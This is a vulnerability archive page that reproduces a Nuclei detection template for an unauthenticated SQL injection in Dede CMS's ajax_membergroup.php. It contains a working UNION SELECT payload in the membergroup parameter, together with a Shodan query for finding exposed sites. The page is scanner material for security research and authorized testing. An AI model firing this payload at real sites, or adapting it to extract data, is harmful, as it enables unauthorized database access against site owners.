---
title: 'dedecms-membergroup-sqli: Dede CMS - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: dedecms
product: Dede CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dedecms/dedecms-membergroup-sqli.yaml
biupoc_url: https://poc.biu.life/ti/ZfSPE5NebPlhbwMXgnsRui-2rs90QIrWkdlCk5uDLaQHM9KhbQ7Vu9ZoS47wTfD43TGWjq8RbG_bAfirpFg06MXWMqE41YnG-Q
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/dedecms/dedecms-membergroup-sqli.yaml
- https://srpopty.github.io/2023/02/27/DedeCMS-V5.7.160-Backend-SQLi-group/
- https://www.cvedetails.com/cve/CVE-2023-27707/
- https://pentest-tools.com/vulnerabilities-exploits/dedecms-5x-sql-injection-vulnerability_19277
- https://vuldb.com/?id.223226
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/dedecms-membergroup-sqli.yaml
- https://s4e.io/tools/dedecms-sql-injection-vulnerability-detection-scanner
---

# dedecms-membergroup-sqli: Dede CMS - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZfSPE5NebPlhbwMXgnsRui-2rs90QIrWkdlCk5uDLaQHM9KhbQ7Vu9ZoS47wTfD43TGWjq8RbG_bAfirpFg06MXWMqE41YnG-Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dede CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dede CMS contains a SQL injection vulnerability which allows remote unauthenticated users to inject arbitrary SQL statements via the ajax_membergroup.php endpoint and the membergroup parameter.shodan: http.html:"DedeCms"

## PoC

```yaml
id: dedecms-membergroup-sqli

info:
  name: Dede CMS - SQL Injection
  author: pikpikcu
  severity: critical
  description: Dede CMS contains a SQL injection vulnerability which allows remote unauthenticated users to inject arbitrary SQL statements via the ajax_membergroup.php endpoint and the membergroup parameter.
  reference:
    - http://www.dedeyuan.com/xueyuan/wenti/1244.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
    cpe: cpe:2.3:a:dedecms:dedecms:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: http.html:"DedeCms"
    product: dedecms
    vendor: dedecms
  tags: sqli,dedecms,vuln
variables:
  num: "999999999"

http:
  - method: GET
    path:
      - "{{BaseURL}}/member/ajax_membergroup.php?action=post&membergroup=@`'`/*!50000Union+*/+/*!50000select+*/+md5({{num}})+--+@`'`"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '{{md5({{num}})}}'
        part: body

      - type: status
        status:
          - 200
# digest: 4b0a004830460221009686c815baab5ed88133a63962255734b06be01c3bf9b3f8debb11020e6647a6022100b1f8d1fa824d43647bbb8bfc138a96859d8469a42b23fc627b1f60e3160554ec:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dedecms-membergroup-sqli-dede-cms-sql-injection.yaml`](../../pocs/2025/2025_dedecms-membergroup-sqli-dede-cms-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dedecms/dedecms-membergroup-sqli.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/dedecms/dedecms-membergroup-sqli.yaml
- https://srpopty.github.io/2023/02/27/DedeCMS-V5.7.160-Backend-SQLi-group/
- https://www.cvedetails.com/cve/CVE-2023-27707/
- https://pentest-tools.com/vulnerabilities-exploits/dedecms-5x-sql-injection-vulnerability_19277
- https://vuldb.com/?id.223226
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/dedecms-membergroup-sqli.yaml
- https://s4e.io/tools/dedecms-sql-injection-vulnerability-detection-scanner
